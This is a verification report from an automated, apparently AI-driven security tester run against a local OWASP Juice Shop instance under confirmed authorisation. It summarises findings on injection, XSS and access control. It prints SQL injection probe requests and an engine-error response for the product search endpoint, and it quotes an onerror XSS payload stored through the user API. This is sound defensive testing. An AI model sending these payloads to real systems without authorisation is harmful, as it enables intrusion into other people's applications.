# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/juice-shop/standard/20261222-155709/assessment/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-22 16:43 UTC · AppSec Verifier 0.1.0a1 (2dab4daa, 2026-12-22) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-22 16:43 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Status** Partial · time limit reached
- **Coverage** 18/59 scheduled findings started (30%) · 18/68 runs including variants
- **Undecided** 5 other · 3 no progress · 1 limit reached (by attempt)
- **Test agent** 115 model calls · 1027.49s · $3.1357 at API prices
- **Technical QA** 8 model calls · 112.91s · $0.4994 at API prices
- **Presentation** 16 model calls · 189.25s · $0.7563 at API prices
- **Evidence QA** 13 model calls · 148.81s · $0.5370 at API prices

## Summary

🟥 **9 verified** · 🟨 9 undecided · ▫ 44 not tested · 57 unsupported or incomplete · 119 of 119 findings selected

**Confirmed by assessment severity** 3 critical · 5 high · 1 medium

**Findings requiring review (5)**

- [T-042](#t-042) · Technical QA needs attention
- [T-035](#t-035) · 3 open evidence issues
- [T-078](#t-078) · Technical QA needs attention
- [T-080](#t-080) · Technical QA needs attention
- [T-081](#t-081) · Technical QA needs attention

**Coverage gaps** 57 unsupported or incomplete · 41 time limit · 3 missing prerequisites

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 3 | 3 | 3 | 0 | 0 | 0 | 0 |
| NoSQL injection | 6 | 6 | 4 | 0 | 2 | 0 | 0 |
| Cross-Site Scripting (XSS) | 11 | 9 | 2 | 0 | 7 | 0 | 2 |
| Access control | 27 | 0 | 0 | 0 | 0 | 0 | 27 |
| Code injection | 4 | 0 | 0 | 0 | 0 | 0 | 4 |
| Other | 57 | 0 | 0 | 0 | 0 | 0 | 57 |
| Template injection | 2 | 0 | 0 | 0 | 0 | 0 | 2 |
| Server-Side Request Forgery (SSRF) | 1 | 0 | 0 | 0 | 0 | 0 | 1 |
| Path traversal | 3 | 0 | 0 | 0 | 0 | 0 | 3 |
| Session cookies | 3 | 0 | 0 | 0 | 0 | 3 | 0 |
| Open redirect | 2 | 0 | 0 | 0 | 0 | 0 | 2 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### SQL injection · 3 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-010](#t-010) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified** | [T-011](#t-011) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (3 variants)** | [T-009](#t-009) · SQL injection in login query allows authentication bypass — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### NoSQL injection · 4 of 6 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-041](#t-041) · NoSQL injection in product review lookup — routes/showProductReviews.ts:36 | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified (3 variants)** | [T-043](#t-043) · NoSQL $where injection in order tracking | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified (2 variants)** | [T-044](#t-044) · NoSQL operator injection in review update — routes/updateProductReviews.ts:18 | 🟠 High | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified** | [T-040](#t-040) · Input in executable NoSQL predicate — routes/showProductReviews.ts:36 | 🟠 High | The response followed the Verifier's fresh control values for the declared input. |
| 🟨 Undecided · Technical QA needs attention | [T-042](#t-042) · Input in executable NoSQL predicate — routes/trackOrder.ts:18 | 🟠 High | Agent stuck: it used the finding's three test plans without a proof. A new run may get further. |
| 🟨 Undecided | [T-097](#t-097) · NoSQL operator injection in review like — routes/likeProductReviews.ts:25 | 🟡 Medium | Agent stuck: it used the finding's three test plans without a proof. A new run may get further. |

### Cross-Site Scripting (XSS) · 2 of 9 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 3 open evidence issues | [T-035](#t-035) · DOM XSS from search query trusted as HTML — search-result.component.ts:146 | 🟠 High | The injected script ran in the browser. |
| 🟥 **Verified (2 variants)** | [T-006](#t-006) · Angular Sanitizer Bypass DOM XSS | **🟡 Medium → 🟠 High** | The injected script ran in the browser. |
| 🟨 Undecided | [T-032](#t-032) · Stored XSS in feedback gallery on About page — about.component.ts:120 | 🟠 High | Agent stuck: the Verifier refused its steps repeatedly, the last an incomplete test plan or step. A new run may get further. |
| 🟨 Undecided | [T-033](#t-033) · Stored XSS in administration user — administration.component.ts:92 | 🟠 High | Agent's assessment: The POST /api/Users write stored a payload containing an onerror-based script (`&lt;img src=x onerror=alert('vrf200b013f'.concat('b560d2fa'))&gt;@test.com`) in the email field of a newly created user, as co |
| 🟨 Undecided | [T-034](#t-034) · Stored XSS in product descriptions — search-result.component.ts:113 | 🟠 High | Agent's assessment: A product was created via POST /api/Products with an onerror-based payload containing the required marker expression, and GET /rest/products/search confirms the raw unsanitized description is stored a |
| 🟨 Undecided · Technical QA needs attention | [T-078](#t-078) · Stored unsanitized client IP header value — routes/saveLoginIp.ts:32 | 🟡 Medium | Agent's assessment: The finding requires setting a custom 'true-client-ip' request header to inject the stored XSS payload via saveLoginIp.ts. |
| 🟨 Undecided · Technical QA needs attention | [T-080](#t-080) · DOM XSS — data-export.component.ts:72 | 🟡 Medium | Agent's assessment: The finding describes document.write(userData) in data-export.component.ts without sanitization, which is a real sink. |
| 🟨 Undecided · Technical QA needs attention | [T-081](#t-081) · DOM XSS from last login IP in token — last-login-ip.component.ts:40 | 🟡 Medium | Agent's assessment: The sink at last-login-ip.component.ts:40 uses bypassSecurityTrustHtml on payload.data.lastLoginIp from the JWT, which would execute HTML if present. |
| 🟨 Undecided | [T-082](#t-082) · DOM XSS from order ID in track result — track-result.component.ts:49 | 🟡 Medium | Limit reached: the run's time limit; raise it with --max-duration. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-006](#t-006) confirmed with a checked proof: likelihood Medium → High, severity Medium → High.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-001"></a>T-001 · Missing ownership checks on basket items, memories, wallet and order history | 🔴 Critical | the run's time limit was reached by an earlier finding |
| <a id="t-004"></a>T-004 · Missing basket ownership checks across basket routes | 🔴 Critical | the run's time limit was reached by an earlier finding |
| <a id="t-016"></a>T-016 · Code injection — routes/userProfile.ts:65 | 🔴 Critical | the run's time limit was reached by an earlier finding |
| <a id="t-017"></a>T-017 · Public registration lets callers set their own role — server.ts:452 | 🔴 Critical | no test method for CWE-915 |
| <a id="t-022"></a>T-022 · Hardcoded JWT signing private key — lib/insecurity.ts:21 | 🔴 Critical | no test method for CWE-798 |
| <a id="t-058"></a>T-058 · Code execution — routes/userProfile.ts:65 | 🔴 Critical | the run's time limit was reached by an earlier finding |
| <a id="t-002"></a>T-002 · Security Question Password Reset | 🟠 High | no test method for CWE-640 |
| <a id="t-003"></a>T-003 · Security Question Password Reset | 🟠 High | no test method for CWE-640 |
| <a id="t-005"></a>T-005 · Missing ownership checks on address, passkey and basket routes | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-008"></a>T-008 · Session Token in localStorage | 🟠 High | no test method for CWE-922 |
| <a id="t-018"></a>T-018 · Non-cryptographic RNG for a secret/token — lib/insecurity.ts:53 | 🟠 High | no test method for CWE-330 |
| <a id="t-020"></a>T-020 · Insecure JWT Verification | 🟠 High | no test method for CWE-347 |
| <a id="t-021"></a>T-021 · Password reset by security answer without attempt — routes/resetPassword.ts:41 | 🟠 High | no test method for CWE-640 |
| <a id="t-023"></a>T-023 · Google OAuth sign-in uses implicit flow without state — login.component.ts:173 | 🟠 High | no test method for CWE-345 |
| <a id="t-024"></a>T-024 · OAuth accounts use a password derived from the e-mail — oauth.component.ts:31 | 🟠 High | no test method for CWE-1391 |
| <a id="t-025"></a>T-025 · Predictable password derived from OAuth email — oauth.component.ts:47 | 🟠 High | no test method for CWE-1391 |
| <a id="t-028"></a>T-028 · Passkey login issues session despite failed verification — routes/passkey.ts:222 | 🟠 High | no test method for CWE-347 |
| <a id="t-029"></a>T-029 · Password change without current password check — routes/changePassword.ts:39 | 🟠 High | no test method for CWE-620 |
| <a id="t-030"></a>T-030 · Passkey registration overwrites another user's — routes/passkey.ts:142 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-031"></a>T-031 · Hardcoded HMAC key protecting security answers — models/securityAnswer.ts:45 | 🟠 High | no test method for CWE-798 |
| <a id="t-036"></a>T-036 · Unvalidated wallet top-up amount — routes/wallet.ts:27 | 🟠 High | no test method for CWE-20 |
| <a id="t-037"></a>T-037 · Data erasure layout injection and path traversal | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-038"></a>T-038 · Zip upload path traversal on extraction — routes/fileUpload.ts:34 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-045"></a>T-045 · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-046"></a>T-046 · XML parser enables external entity loading — lib/xml.ts:35 | 🟠 High | no test method for CWE-611 |
| <a id="t-047"></a>T-047 · Unsalted MD5 used as password hash — lib/insecurity.ts:41 | 🟠 High | no test method for CWE-916 |
| <a id="t-048"></a>T-048 · Session token stored in localStorage and script-set — login.component.ts:150 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-049"></a>T-049 · Any authenticated user can list all user accounts — server.ts:393 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-050"></a>T-050 · Unauthenticated memories endpoint exposes full user — routes/memory.ts:24 | 🟠 High | no test method for CWE-359 |
| <a id="t-051"></a>T-051 · Unauthenticated listing and download of sensitive — routes/logfileServer.ts:14 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-053"></a>T-053 · Hardcoded TLS private key in Terraform | 🟠 High | no test method for CWE-798 |
| <a id="t-054"></a>T-054 · Server-side request forgery — routes/profileImageUrlUpload.ts:24 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-055"></a>T-055 · JSONP endpoint leaks user data cross-origin — routes/currentUser.ts:58 | 🟠 High | no test method for CWE-942 |
| <a id="t-056"></a>T-056 · Passwords stored with unsalted MD5 hash in model setter — models/user.ts:73 | 🟠 High | no test method for CWE-916 |
| <a id="t-057"></a>T-057 · Untrusted order lines evaluated in notevil sandbox — routes/b2bOrder.ts:23 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-059"></a>T-059 · Any user can edit any product review — routes/updateProductReviews.ts:18 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-060"></a>T-060 · Any authenticated user can read other users' records — server.ts:395 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-061"></a>T-061 · Unauthenticated read of any recycle record by id — server.ts:418 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-065"></a>T-065 · Log and encryption key files served — routes/logfileServer.ts:14 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-067"></a>T-067 · Any authenticated user can create products without a role check — server.ts:399 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-068"></a>T-068 · Unauthenticated product update — server.ts:538 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-069"></a>T-069 · Missing authorization on generated PUT endpoints — server.ts:540 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-070"></a>T-070 · Sensitive Routes Registered Without Authentication Middleware | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-071"></a>T-071 · Registration accepts a privileged role from the request body — server.ts:450 | 🟠 High | no test method for CWE-915 |
| <a id="t-072"></a>T-072 · Template injection — routes/userProfile.ts:90 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-007"></a>T-007 · Unpinned CI, Docker and GitHub Action dependencies | 🟡 Medium | no test method for CWE-829 |
| <a id="t-073"></a>T-073 · TOTP verification lacks per-account attempt limit — server.ts:489 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-074"></a>T-074 · OAuth implicit flow without state or PKCE — login.component.ts:173 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-075"></a>T-075 · Open redirect — routes/redirect.ts:18 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-076"></a>T-076 · Unauthenticated review creation — routes/createProductReviews.ts:26 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-077"></a>T-077 · Password change enforces no strength policy — routes/changePassword.ts:51 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-079"></a>T-079 · Redirect allow-list bypass — lib/insecurity.ts:136 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-083"></a>T-083 · Missing Container Image Signing — ci.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-084"></a>T-084 · Heroku CLI installed by piping remote script to shell — ci.yml:352 | 🟡 Medium | no test method for CWE-494 |
| <a id="t-085"></a>T-085 · Dependency Install Scripts Run at Build Time — Dockerfile:5 | 🟡 Medium | no test method for CWE-506 |
| <a id="t-086"></a>T-086 · Unaudited npm Lifecycle Script — package.json:56 | 🟡 Medium | no test method for CWE-506 |
| <a id="t-087"></a>T-087 · Unpinned Container Base Image | 🟡 Medium | no test method for CWE-1104 |
| <a id="t-088"></a>T-088 · Chatbot coupon discount enforced only by prompt — routes/chat.ts:180 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-089"></a>T-089 · Expression evaluation in B2B order endpoint — routes/b2bOrder.ts:23 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-090"></a>T-090 · Cookie-authenticated data erasure lacks CSRF — routes/dataErasure.ts:76 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-091"></a>T-091 · Cross-site request forgery — routes/updateUserProfile.ts:38 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-092"></a>T-092 · Non-atomic wallet debit and unvalidated order total — routes/order.ts:150 | 🟡 Medium | no test method for CWE-362 |
| <a id="t-093"></a>T-093 · Wallet top-up amount is taken from the request body — routes/wallet.ts:27 | 🟡 Medium | no test method for CWE-602 |
| <a id="t-094"></a>T-094 · Product review creation takes author — routes/createProductReviews.ts:26 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-095"></a>T-095 · Feedback creation trusts the owner UserId from the body — server.ts:432 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-096"></a>T-096 · Feedback creation accepts a caller-chosen UserId — server.ts:436 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-098"></a>T-098 · Input sanitization skipped or weakened in model setters — models/user.ts:60 | 🟡 Medium | no test method for CWE-116 |
| <a id="t-099"></a>T-099 · Authentication details endpoint lists all — routes/authenticatedUsers.ts:12 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-100"></a>T-100 · Session token cookie set without HttpOnly, Secure — lib/insecurity.ts:192 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-101"></a>T-101 · Password change credentials sent in GET query string — user.service.ts:54 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-102"></a>T-102 · OAuth access token placed in URL query — user.service.ts:68 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-103"></a>T-103 · Path traversal — routes/dataErasure.ts:104 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-104"></a>T-104 · FTP allow-list bypass — routes/fileServer.ts:32 | 🟡 Medium | no test method for CWE-158 |
| <a id="t-105"></a>T-105 · Unauthenticated application configuration — routes/appConfiguration.ts:15 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-106"></a>T-106 · Security question endpoint reveals registered — routes/securityQuestion.ts:21 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-107"></a>T-107 · Encryption key files served without authentication — routes/keyServer.ts:14 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-108"></a>T-108 · Unauthenticated access log browsing and download — routes/logfileServer.ts:14 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-109"></a>T-109 · CAPTCHA answer returned to the client — routes/captcha.ts:31 | 🟡 Medium | no test method for CWE-602 |
| <a id="t-110"></a>T-110 · Compute Resource With a Public IP Address | 🟡 Medium | no test method for CWE-668 |
| <a id="t-111"></a>T-111 · Session token cookie set without HttpOnly — routes/updateUserProfile.ts:42 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-112"></a>T-112 · Payment card numbers stored without protection — models/card.ts:38 | 🟡 Medium | no test method for CWE-311 |
| <a id="t-113"></a>T-113 · Unbounded unauthenticated growth of wallet address — routes/web3Wallet.ts:16 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-114"></a>T-114 · Password-reset rate limiter keyed on spoofable X-Forwarded-For — server.ts:376 | 🟡 Medium | no test method for CWE-307 |
| <a id="t-115"></a>T-115 · Unrestricted remote file download — routes/profileImageUrlUpload.ts:30 | 🟡 Medium | no test method for CWE-434 |
| <a id="t-116"></a>T-116 · Unauthenticated chat endpoint lacks consumption limits — routes/chat.ts:210 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-117"></a>T-117 · Unbounded memory image disk uploads — server.ts:738 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-118"></a>T-118 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-119"></a>T-119 · Missing Workflow Permissions Block | 🟡 Medium | no test method for CWE-732 |
| <a id="t-120"></a>T-120 · Basket item ownership check bypassed by duplicate — routes/basketItems.ts:42 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-121"></a>T-121 · Order tracking returns orders without checking — routes/trackOrder.ts:18 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-122"></a>T-122 · Basket items readable and deletable across users — server.ts:538 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-123"></a>T-123 · Security answer creation accepts any user id — server.ts:538 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-124"></a>T-124 · Deluxe upgrade granted without payment — routes/deluxe.ts:43 | 🟡 Medium | no test method for CWE-841 |
| <a id="t-125"></a>T-125 · Chatbot coupon tool has no server-side permission — routes/chat.ts:185 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-126"></a>T-126 · Any authenticated user can delete feedback — server.ts:538 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-127"></a>T-127 · Unauthenticated metrics endpoint exposes operational data — server.ts:714 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-128"></a>T-128 · Metrics endpoint exposed without authentication — server.ts:769 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-129"></a>T-129 · Owner field UserId accepted from request body on create — server.ts:416 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-130"></a>T-130 · Chatbot coupon tool lacks server-side policy enforcement — routes/chat.ts:185 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-136"></a>T-136 · Sanitizer bypass on captcha markup rendered — data-export.component.ts:58 | 🟢 Low | the run's time limit was reached by an earlier finding |
| <a id="t-137"></a>T-137 · Unquoted HTML attribute with templated email — views/dataErasureForm.hbs:38 | 🟢 Low | the run's time limit was reached by an earlier finding |

## Tested findings

### SQL injection

<a id="t-010"></a>
#### 🟥 T-010 · SQL injection in product search query — routes/search.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-22 16:43 UTC | [F-010](../assessment/appsec-assessment-juice-shop-standard.html#t-010) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **4** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **5** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **10** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 17 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 18 | `GET /rest/products/search?q=apple%25%27+AND+%28175850%3D175850%29+--+` | anonymous | 500, 942 bytes |

##### Evidence images

![Evidence image evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-http-1.png](evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-http-2.png](evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-http-2.png)

![Evidence image evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-explanation-1.png](evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-010-e6c265dd665bf725-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, whose answer is withheld or not kept; mark 1, which is not in the URL-decoded request of step 3. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 6, 7, 8, 9, 10, 11, 12, 13, 14.

```text
Test agent's account: An anonymous GET to /rest/products/search with an unescaped apostrophe in q crashes the backend with a 500 engine error, while the same input with the apostrophe balanced/escaped returns normally (200), showing the backend treats the raw apostrophe as SQL syntax rather than literal data.
```

**Attack · step 3** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Anonymous GET with syntax-breaking apostrophe in q
Verifier's observation: engine error
⟦500 Internal Server Error⟧: Engine error triggered only by the apostrophe
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 ⟦500 Internal Server Error⟧

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 4** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Same input with apostrophe balanced (escaped) — no error
Verifier's observation: no engine error
⟦200 OK⟧: Balanced apostrophe pair parses without error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 ⟦200 OK⟧

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
Test agent: Control probe with double-quote character — no error
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 8** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 10** (balanced "'") · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
input, decoded: apple''
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%27%27⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 12** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 14** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 7** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 9** (syntax break "'") · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
input, decoded: apple'
engine error: yes
```

```http
GET /rest/products/search?q=⟦apple%27⟧ HTTP/1.1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error: ⟦SQLITE_ERROR: near "'%'": syntax error⟧ OWASP Juice Shop (Express ^4.22.1) 500 Error: SQLITE_ERROR: near "'%'": syntax error
```

**Attack · step 11** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 14 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 942 B

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: the controls stopped at step 18, where control 'true #1' got HTTP 500: the template does not form a valid statement there
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-010-e6c265dd665bf725-exchanges.json`, `evidence/T-010-e6c265dd665bf725-poc.har`, `evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-http-1.png`, `evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-http-2.png`, `evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-explanation-1.png` · [test details](#details-t-010)

<a id="t-011"></a>
#### 🟥 T-011 · SQL injection in product search query — routes/search.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-22 16:45 UTC | [F-011](../assessment/appsec-assessment-juice-shop-standard.html#t-011) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 5, 11: no engine error; balanced '"', steps 7, 13: no engine error; balanced '`', steps 9, 15: no engine error; syntax break "'", steps 4, 10: engine error; syntax break '"', steps 6, 12: no engine error; syntax break '`', steps 8, 14: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

